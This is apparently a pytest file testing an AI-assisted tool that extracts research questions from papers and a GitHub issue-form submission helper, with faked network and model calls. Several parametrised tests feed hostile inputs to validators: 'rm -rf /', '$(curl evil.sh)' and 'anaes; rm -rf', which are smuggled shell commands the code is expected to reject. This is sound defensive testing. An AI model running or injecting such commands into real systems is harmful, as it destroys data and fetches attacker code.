"""Tests for tools/ai_extract.py. No network: sources, OpenAlex and the AI model are replaced by fakes."""
import json
import shutil

import pytest
from conftest import ROOT

import ai_extract as ax

PAPER = [
    {"id": "P1", "section": "ABSTRACT", "text": "Portable EEG may predict delirium after surgery in older adults."},
    {"id": "P2", "section": "DISCUSS", "text": "Future work should prioritize the expansion of our protocol to larger, "
                                               "multi-center cohorts for further external validation and to ensure "
                                               "generalizability across diverse surgical populations."},
]
SRC = {"identifier": "PMID:12345678", "requested": "PMID:12345678", "title": "A test paper", "passages": PAPER,
       "licence": "CC-BY", "origin": "pmc-oa-full-text", "retrieved": "2026-12-02"}
CTX = {"area": {"domain": "Health Sciences", "field": "Medicine", "subfield": "Anesthesiology and Pain Medicine",
                "assigned_by": "openalex"},
       "related_areas": ["Anesthesia and Sedative Agents"],
       "document": {"identifier": "PMID:12345678", "title": "A test paper", "year": 2025, "licence": "pointer-only",
                    "retrieved": "2026-12-02"}}
PROV = {"method": "automated", "contributor": "tester", "tool": "frontier-ai-extract 0.1", "model": "fake-model"}


def good(**over):
    c = {
        "question": "Do portable EEG delirium models keep their accuracy in larger multi-centre surgical cohorts?",
        "statement": "The authors say their model still needs testing outside the two hospitals where it is built.",
        "context_abstract": "B" * 200,
        "section": "Discussion, future work",
        "tier": 2,
        "anchor_passage": "P2",
        "anchor_text": "expansion of our protocol to larger, multi-center cohorts for further external validation",
        "confidence": "high",
    }
    c.update(over)
    return c


@pytest.fixture
def repo(registry):
    shutil.copytree(ROOT / "tools", registry / "tools", ignore=shutil.ignore_patterns("__pycache__"))
    return registry


def build(repo, candidates, **kw):
    return ax.build_records(candidates, SRC, "anaes", PROV, kw.get("max_q", 5), "x@example.org", base=repo,
                            context=CTX)


def test_normalise_identifier():
    assert ax.normalise_identifier(" 39322472 ") == "PMID:39322472"
    assert ax.normalise_identifier("pmid: 39322472") == "PMID:39322472"
    assert ax.normalise_identifier("pmc11589382") == "PMCID:PMC11589382"
    assert ax.normalise_identifier("https://doi.org/10.1016/j.bja.2024.08.007") == "DOI:10.1016/j.bja.2024.08.007"
    assert ax.normalise_identifier("https://arxiv.org/abs/2512.23455v1") == "arXiv:2512.23455v1"
    with pytest.raises(ax.ExtractError):
        ax.normalise_identifier("rm -rf /")


def test_slug():
    assert ax.slug("DOI:10.1016/j.bja.2024.08.007") == "doi10-1016-j-bja-2024-08-007"
    assert ax.slug("arXiv:2512.23455v2") == "arxiv2512-23455"


def test_parse_model_output_tolerates_surrounding_text():
    assert ax.parse_model_output('Here you go:\n{"questions": []}\nDone.') == []
    with pytest.raises(ax.ExtractError):
        ax.parse_model_output("no json here")


def test_good_candidate_becomes_valid_automated_record(repo):
    written, rejected = build(repo, [good()])
    assert rejected == []
    rec = json.loads(written[0].read_text())
    assert rec["id"] == "q-anaes-pmid12345678-ai1"
    assert rec["status"] == "proposed"
    assert rec["provenance"]["method"] == "automated"
    assert rec["context"]["document"]["licence"] == "CC-BY"  # licence of the full text wins over pointer-only
    assert "anchor_text" not in json.dumps(rec)  # the copied anchor is never stored


@pytest.mark.parametrize("change, reason", [
    ({"anchor_text": "this sentence does not appear anywhere in the test paper"}, "not found in the paper"),
    ({"statement": "Future work should prioritize the expansion of our protocol to larger cohorts."}, "copies"),
    ({"question": "Is it open"}, "question mark"),
    ({"tier": 5}, "tier"),
    ({"confidence": "low"}, "confidence"),
    ({"context_abstract": "too short"}, "context_abstract"),
])
def test_bad_candidates_are_rejected(repo, change, reason):
    written, rejected = build(repo, [good(**change)])
    assert written == []
    assert reason in rejected[0][1]


def test_duplicates_within_batch_and_against_registry(repo):
    written, rejected = build(repo, [good(), good()])
    assert len(written) == 1 and "duplicate" in rejected[0][1]
    existing = "Does treatment X reduce outcome Y in adults after surgery?"  # the fixture's question
    _, rejected = build(repo, [good(question=existing)])
    assert "duplicate of q-test-01" in rejected[0][1]


def test_max_questions_and_unique_ids(repo):
    c2 = good(question="Does acting on predicted delirium risk lower delirium rates after elective surgery?")
    written, rejected = build(repo, [good(), c2], max_q=1)
    assert len(written) == 1 and rejected[0][1] == "over the limit"
    written, _ = build(repo, [c2])
    assert written[0].stem == "q-anaes-pmid12345678-ai2"  # does not overwrite ai1


def test_bad_domain(repo):
    with pytest.raises(ax.ExtractError):
        ax.build_records([good()], SRC, "Bad Domain", PROV, 5, "x", base=repo, context=CTX)


class FakeResponse:
    def __init__(self, status, payload):
        self.status_code, self._payload, self.text = status, payload, json.dumps(payload)

    def json(self):
        return self._payload


def test_call_model_anthropic_and_openai(monkeypatch):
    sent = []

    def fake_post(url, json=None, headers=None, timeout=None):
        sent.append((url, json, headers))
        if "anthropic" in url:
            return FakeResponse(200, {"content": [{"type": "text", "text": '{"questions": []}'}]})
        return FakeResponse(200, {"choices": [{"message": {"content": '{"questions": []}'}}]})

    monkeypatch.setattr(ax.requests, "post", fake_post)
    cfg = {"provider": "anthropic", "model": "m", "key": "k", "base_url": ""}
    assert ax.call_model(cfg, "sys", "user") == '{"questions": []}'
    assert sent[-1][2]["x-api-key"] == "k" and sent[-1][1]["system"] == "sys"
    cfg = {"provider": "openai", "model": "m", "key": "k", "base_url": "https://example.org/v1"}
    assert ax.call_model(cfg, "sys", "user") == '{"questions": []}'
    assert sent[-1][0] == "https://example.org/v1/chat/completions"
    assert sent[-1][2]["Authorization"] == "Bearer k"


def test_model_config_needs_key(monkeypatch):
    for var in ("FRONTIER_AI_API_KEY", "ANTHROPIC_API_KEY", "OPENAI_API_KEY", "FRONTIER_AI_PROVIDER"):
        monkeypatch.delenv(var, raising=False)
    args = type("A", (), {"provider": None, "model": None, "base_url": None})()
    with pytest.raises(ax.ExtractError, match="No API key"):
        ax.model_config(args)
    monkeypatch.setenv("FRONTIER_AI_API_KEY", "k")
    assert ax.model_config(args)["model"] == "claude-sonnet-5-5"


def test_prompt_puts_discussion_first_when_cut(monkeypatch):
    monkeypatch.setattr(ax, "MAX_SOURCE_CHARS", 250)
    text = ax.source_for_prompt(SRC)
    assert "[P2 | DISCUSS]" in text and "[P1 | ABSTRACT]" not in text


def test_bioc_licence_names_are_mapped():
    assert ax.BIOC_LICENCES["CC BY-NC-ND"] == "CC-BY-NC-ND"
    assert set(ax.BIOC_LICENCES.values()) <= set(ax.LICENCE_MAP.values())


# --- issue form helper ----------------------------------------------------------------------

import ai_issue_submit as ais  # noqa: E402

FORM = """### Paper identifier

https://doi.org/10.1016/j.bja.2024.08.007

### Domain short code

Anaes

### Maximum number of questions

10

### Terms

- [X] I release the resulting records into the public domain under CC0 1.0.
- [X] I understand the records are AI-generated and stay marked unverified until a person checks them.

### Notes for the reviewer (optional)

_No response_"""


def test_parse_and_validate_form():
    clean, problems = ais.validate_form(ais.parse_form(FORM))
    assert problems == []
    assert clean == {"identifier": "DOI:10.1016/j.bja.2024.08.007", "domain": "anaes", "max": 10}


@pytest.mark.parametrize("old, new, msg", [
    ("https://doi.org/10.1016/j.bja.2024.08.007", "$(curl evil.sh)", "Unrecognised identifier"),
    ("Anaes", "anaes; rm -rf", "Domain short code"),
    ("- [X] I understand", "- [ ] I understand", "terms must be ticked"),
])
def test_form_problems(old, new, msg):
    _, problems = ais.validate_form(ais.parse_form(FORM.replace(old, new)))
    assert any(msg in p for p in problems)


def test_check_without_key_comments_and_stops(tmp_path, monkeypatch):
    calls = []
    monkeypatch.setattr(ais, "gh", lambda *a, check=True: calls.append(a) or "[]")
    monkeypatch.setenv("HAS_KEY", "false")
    event = tmp_path / "event.json"
    event.write_text(json.dumps({"issue": {"number": 7, "user": {"login": "alice"}, "body": FORM}}))
    out = tmp_path / "out"
    ais.cmd_check(type("A", (), {"event": str(event), "out": str(out), "run_url": "u"})())
    assert "ok=false" in out.read_text()
    assert any(a[:2] == ("issue", "comment") and "not switched on" in a[-1] for a in calls)


def test_check_with_key_sets_outputs(tmp_path, monkeypatch):
    monkeypatch.setattr(ais, "gh", lambda *a, check=True: "[]")
    monkeypatch.setenv("HAS_KEY", "true")
    event = tmp_path / "event.json"
    event.write_text(json.dumps({"issue": {"number": 7, "user": {"login": "alice"}, "body": FORM}}))
    out = tmp_path / "out"
    ais.cmd_check(type("A", (), {"event": str(event), "out": str(out), "run_url": "u"})())
    text = out.read_text()
    assert "ok=true" in text and "identifier=DOI:10.1016/j.bja.2024.08.007" in text
    assert "branch=ai/issue-7-doi10-1016-j-bja-2024-08-007" in text and "author=alice" in text


def test_check_daily_limit(tmp_path, monkeypatch):
    monkeypatch.setattr(ais, "gh", lambda *a, check=True: json.dumps([{"number": i} for i in range(5)])
                        if a[0] == "issue" and a[1] == "list" else "")
    monkeypatch.setenv("HAS_KEY", "true")
    event = tmp_path / "event.json"
    event.write_text(json.dumps({"issue": {"number": 7, "user": {"login": "alice"}, "body": FORM}}))
    out = tmp_path / "out"
    ais.cmd_check(type("A", (), {"event": str(event), "out": str(out), "run_url": "u"})())
    assert "ok=false" in out.read_text()
